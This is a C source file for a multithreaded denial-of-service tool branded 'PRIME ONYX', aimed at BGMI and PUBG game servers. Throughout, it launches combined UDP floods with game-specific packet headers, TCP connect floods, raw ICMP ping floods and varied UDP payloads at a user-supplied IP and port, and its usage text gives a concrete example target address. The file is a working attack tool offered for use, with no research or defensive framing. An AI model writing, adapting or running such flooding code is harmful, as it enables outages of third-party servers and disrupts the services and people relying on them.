#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <netinet/udp.h>
#include <signal.h>

// ============================================
// CONFIGURATION
// ============================================
#define PACKET_SIZE 1024
#define UDP_THREADS 500
#define TCP_THREADS 200
#define BURST_SIZE 100

volatile int stop = 0;

void handler(int sig) {
    stop = 1;
    printf("\n[!] Attack stopped\n");
}

void banner() {
    printf("\n");
    printf("╔══════════════════════════════════════════════════════════════════╗\n");
    printf("║         PRIME ONYX - MULTI ATTACK (UDP + TCP + ICMP)            ║\n");
    printf("║                    BGMI | PUBG | GAME SERVERS                    ║\n");
    printf("╚══════════════════════════════════════════════════════════════════╝\n");
}

void usage() {
    banner();
    printf("\n╔══════════════════════════════════════════════════════════════════╗\n");
    printf("║ Usage: ./multiattack <IP> <PORT> <TIME> <THREADS>                 ║\n");
    printf("║ Example: ./multiattack 34.4.24.64 26861 300 500                  ║\n");
    printf("║                                                                    ║\n");
    printf("║ Attack Types (Auto - All combined):                               ║\n");
    printf("║   • UDP Flood (BGMI packets)                                      ║\n");
    printf("║   • TCP Connect Flood                                            ║\n");
    printf("║   • ICMP Ping Flood                                              ║\n");
    printf("╚══════════════════════════════════════════════════════════════════╝\n\n");
    exit(1);
}

typedef struct {
    char ip[16];
    int port;
    int duration;
    int thread_id;
    unsigned long long count;
} attack_data;

// ============================================
// UDP FLOOD (BGMI Style)
// ============================================
void* udp_flood(void* arg) {
    attack_data* data = (attack_data*)arg;
    int sock;
    struct sockaddr_in target;
    char packet[PACKET_SIZE];
    time_t end_time;
    
    sock = socket(AF_INET, SOCK_DGRAM, 0);
    if(sock < 0) return NULL;
    
    int opt = 1;
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    int buffer = 8 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &buffer, sizeof(buffer));
    
    // BGMI specific packet
    for(int i = 0; i < PACKET_SIZE; i++) {
        packet[i] = rand() % 256;
    }
    packet[0] = 0x16;
    packet[1] = 0x9e;
    packet[2] = 0x56;
    packet[3] = 0xc2;
    
    memset(&target, 0, sizeof(target));
    target.sin_family = AF_INET;
    target.sin_port = htons(data->port);
    target.sin_addr.s_addr = inet_addr(data->ip);
    
    end_time = time(NULL) + data->duration;
    data->count = 0;
    
    while(time(NULL) < end_time && !stop) {
        if(sendto(sock, packet, PACKET_SIZE, 0, (struct sockaddr*)&target, sizeof(target)) > 0) {
            data->count++;
        }
    }
    
    close(sock);
    return NULL;
}

// ============================================
// TCP CONNECT FLOOD
// ============================================
void* tcp_flood(void* arg) {
    attack_data* data = (attack_data*)arg;
    struct sockaddr_in target;
    time_t end_time;
    unsigned long long local_count = 0;
    
    memset(&target, 0, sizeof(target));
    target.sin_family = AF_INET;
    target.sin_port = htons(data->port);
    target.sin_addr.s_addr = inet_addr(data->ip);
    
    end_time = time(NULL) + data->duration;
    
    while(time(NULL) < end_time && !stop) {
        int sock = socket(AF_INET, SOCK_STREAM, 0);
        if(sock >= 0) {
            fcntl(sock, F_SETFL, O_NONBLOCK);
            connect(sock, (struct sockaddr*)&target, sizeof(target));
            close(sock);
            local_count++;
        }
    }
    
    data->count = local_count;
    return NULL;
}

// ============================================
// ICMP PING FLOOD
// ============================================
void* icmp_flood(void* arg) {
    attack_data* data = (attack_data*)arg;
    int sock;
    struct sockaddr_in target;
    char packet[64];
    time_t end_time;
    
    sock = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if(sock < 0) {
        // ICMP may need root, skip silently
        return NULL;
    }
    
    memset(packet, 0x08, 64);  // ICMP Echo Request
    packet[0] = 0x08;  // Type
    packet[1] = 0x00;  // Code
    
    memset(&target, 0, sizeof(target));
    target.sin_family = AF_INET;
    target.sin_addr.s_addr = inet_addr(data->ip);
    
    end_time = time(NULL) + data->duration;
    data->count = 0;
    
    while(time(NULL) < end_time && !stop) {
        sendto(sock, packet, 64, 0, (struct sockaddr*)&target, sizeof(target));
        data->count++;
    }
    
    close(sock);
    return NULL;
}

// ============================================
// UDP VARIATION (Different Payloads)
// ============================================
void* udp_variation(void* arg) {
    attack_data* data = (attack_data*)arg;
    int sock;
    struct sockaddr_in target;
    char packet[PACKET_SIZE];
    time_t end_time;
    char* variations[] = {"BGMI", "PUBG", "FLOOD", "ATTACK", "PRIME", "ONYX", "DDoS", "GAME"};
    int var_count = 8;
    int idx = 0;
    
    sock = socket(AF_INET, SOCK_DGRAM, 0);
    if(sock < 0) return NULL;
    
    memset(&target, 0, sizeof(target));
    target.sin_family = AF_INET;
    target.sin_port = htons(data->port);
    target.sin_addr.s_addr = inet_addr(data->ip);
    
    end_time = time(NULL) + data->duration;
    data->count = 0;
    
    while(time(NULL) < end_time && !stop) {
        memset(packet, variations[idx % var_count][0], PACKET_SIZE);
        packet[0] = 0x16;
        packet[1] = 0x9e;
        packet[2] = 0x56;
        packet[3] = 0xc2;
        
        sendto(sock, packet, PACKET_SIZE, 0, (struct sockaddr*)&target, sizeof(target));
        data->count++;
        idx++;
    }
    
    close(sock);
    return NULL;
}

// ============================================
// MAIN - LAUNCH ALL ATTACKS SIMULTANEOUSLY
// ============================================
int main(int argc, char* argv[]) {
    signal(SIGINT, handler);
    
    if(argc != 5) usage();
    
    char* ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int threads = atoi(argv[4]);
    
    if(port < 1 || port > 65535) {
        printf("Invalid port!\n");
        return 1;
    }
    if(duration < 1 || duration > 3600) {
        printf("Duration 1-3600 seconds!\n");
        return 1;
    }
    if(threads < 1 || threads > 1000) {
        printf("Threads 1-1000!\n");
        return 1;
    }
    
    banner();
    
    printf("\n╔══════════════════════════════════════════════════════════════════╗\n");
    printf("║                    MULTI ATTACK STARTED                           ║\n");
    printf("╠══════════════════════════════════════════════════════════════════╣\n");
    printf("║ Target      : %s:%d\n", ip, port);
    printf("║ Duration    : %d seconds\n", duration);
    printf("║ UDP Threads : %d\n", threads);
    printf("║ TCP Threads : %d\n", threads/2);
    printf("║ Attack Types: UDP + TCP + ICMP + Variation\n");
    printf("╚══════════════════════════════════════════════════════════════════╝\n\n");
    
    printf("🔥 Launching MULTI ATTACK on %s:%d...\n", ip, port);
    printf("⚡ Attack types running simultaneously:\n");
    printf("   • UDP Flood (BGMI packets) - %d threads\n", threads);
    printf("   • TCP Connect Flood - %d threads\n", threads/2);
    printf("   • ICMP Ping Flood - 50 threads\n");
    printf("   • UDP Variation - 100 threads\n\n");
    
    // UDP Threads
    pthread_t udp_tids[threads];
    attack_data udp_data[threads];
    for(int i = 0; i < threads; i++) {
        strcpy(udp_data[i].ip, ip);
        udp_data[i].port = port;
        udp_data[i].duration = duration;
        udp_data[i].thread_id = i + 1;
        udp_data[i].count = 0;
        pthread_create(&udp_tids[i], NULL, udp_flood, &udp_data[i]);
    }
    
    // TCP Threads
    int tcp_threads = threads / 2;
    pthread_t tcp_tids[tcp_threads];
    attack_data tcp_data[tcp_threads];
    for(int i = 0; i < tcp_threads; i++) {
        strcpy(tcp_data[i].ip, ip);
        tcp_data[i].port = port;
        tcp_data[i].duration = duration;
        tcp_data[i].thread_id = i + 1;
        tcp_data[i].count = 0;
        pthread_create(&tcp_tids[i], NULL, tcp_flood, &tcp_data[i]);
    }
    
    // ICMP Threads
    pthread_t icmp_tids[50];
    attack_data icmp_data[50];
    for(int i = 0; i < 50; i++) {
        strcpy(icmp_data[i].ip, ip);
        icmp_data[i].port = port;
        icmp_data[i].duration = duration;
        icmp_data[i].thread_id = i + 1;
        icmp_data[i].count = 0;
        pthread_create(&icmp_tids[i], NULL, icmp_flood, &icmp_data[i]);
    }
    
    // Variation Threads
    pthread_t var_tids[100];
    attack_data var_data[100];
    for(int i = 0; i < 100; i++) {
        strcpy(var_data[i].ip, ip);
        var_data[i].port = port;
        var_data[i].duration = duration;
        var_data[i].thread_id = i + 1;
        var_data[i].count = 0;
        pthread_create(&var_tids[i], NULL, udp_variation, &var_data[i]);
    }
    
    printf("✅ ALL ATTACKS LAUNCHED!\n");
    printf("⏳ Running for %d seconds...\n\n", duration);
    
    // Progress
    for(int elapsed = 30; elapsed <= duration && !stop; elapsed += 30) {
        sleep(30);
        if(!stop) {
            printf("⏳ Progress: %d/%d sec (%d min left)\n", elapsed, duration, (duration - elapsed)/60);
        }
    }
    
    // Wait for threads
    for(int i = 0; i < threads; i++) pthread_join(udp_tids[i], NULL);
    for(int i = 0; i < tcp_threads; i++) pthread_join(tcp_tids[i], NULL);
    for(int i = 0; i < 50; i++) pthread_join(icmp_tids[i], NULL);
    for(int i = 0; i < 100; i++) pthread_join(var_tids[i], NULL);
    
    // Calculate totals
    unsigned long long total_udp = 0, total_tcp = 0, total_icmp = 0, total_var = 0;
    for(int i = 0; i < threads; i++) total_udp += udp_data[i].count;
    for(int i = 0; i < tcp_threads; i++) total_tcp += tcp_data[i].count;
    for(int i = 0; i < 50; i++) total_icmp += icmp_data[i].count;
    for(int i = 0; i < 100; i++) total_var += var_data[i].count;
    
    unsigned long long total = total_udp + total_tcp + total_icmp + total_var;
    
    printf("\n╔══════════════════════════════════════════════════════════════════╗\n");
    printf("║                    MULTI ATTACK COMPLETED                         ║\n");
    printf("╠══════════════════════════════════════════════════════════════════╣\n");
    printf("║ UDP Packets     : %llu\n", total_udp);
    printf("║ TCP Connections : %llu\n", total_tcp);
    printf("║ ICMP Packets    : %llu\n", total_icmp);
    printf("║ Variation       : %llu\n", total_var);
    printf("║ TOTAL PACKETS   : %llu\n", total);
    printf("║ Status          : ✅ Target FLOODED\n");
    printf("╚══════════════════════════════════════════════════════════════════╝\n");
    
    return 0;
}